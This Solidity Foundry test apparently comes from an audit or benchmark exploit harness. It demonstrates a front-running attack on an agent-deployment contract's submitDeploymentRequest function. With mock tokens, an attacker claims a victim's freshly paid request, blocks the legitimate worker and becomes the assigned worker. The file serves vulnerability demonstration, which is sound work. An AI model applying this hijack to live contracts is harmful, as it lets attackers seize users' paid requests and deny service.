// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_213_L00_r1 is ExhibitHarness {
    address internal victim;
    address internal attacker;
    address internal worker;

    function _createPaidRequest(address user, bytes32 pid, string memory proposal)
        internal
        returns (bytes32 requestID)
    {
        vm.prank(user);
        requestID = blueprint.createAgentWithToken(
            pid,
            proposal,
            address(0),
            "https://server.example",
            address(mockToken)
        );
    }

    function exploit() internal override {
        victim = vm.addr(0xB0B);
        attacker = vm.addr(0xA77AC);
        worker = vm.addr(0x123456);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pidA = bytes32(uint256(0xA1));
        bytes32 pidB = bytes32(uint256(0xB2));

        bytes32 reqA = _createPaidRequest(victim, pidA, "proposalA");
        bytes32 reqB = _createPaidRequest(victim, pidB, "proposalB");

        bytes memory dataA = abi.encodeWithSelector(
            blueprint.submitDeploymentRequest.selector,
            pidA,
            reqA
        );
        vm.startPrank(worker);
        bool okBefore = _probe("submitDeploymentRequest", address(blueprint), dataA);
        vm.stopPrank();
        assertTrue(okBefore, "legitimate worker could not claim before attack");

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pidB, reqB);

        bytes memory dataB = abi.encodeWithSelector(
            blueprint.submitDeploymentRequest.selector,
            pidB,
            reqB
        );
        vm.startPrank(worker);
        bool okAfter = _probe("submitDeploymentRequest", address(blueprint), dataB);
        vm.stopPrank();
        assertFalse(okAfter, "attacker did not block fresh legitimate request");

        (, address assignedWorker) = blueprint.requestDeploymentStatus(reqB);
        assertEq(assignedWorker, attacker, "attacker did not become assigned worker");
    }
}
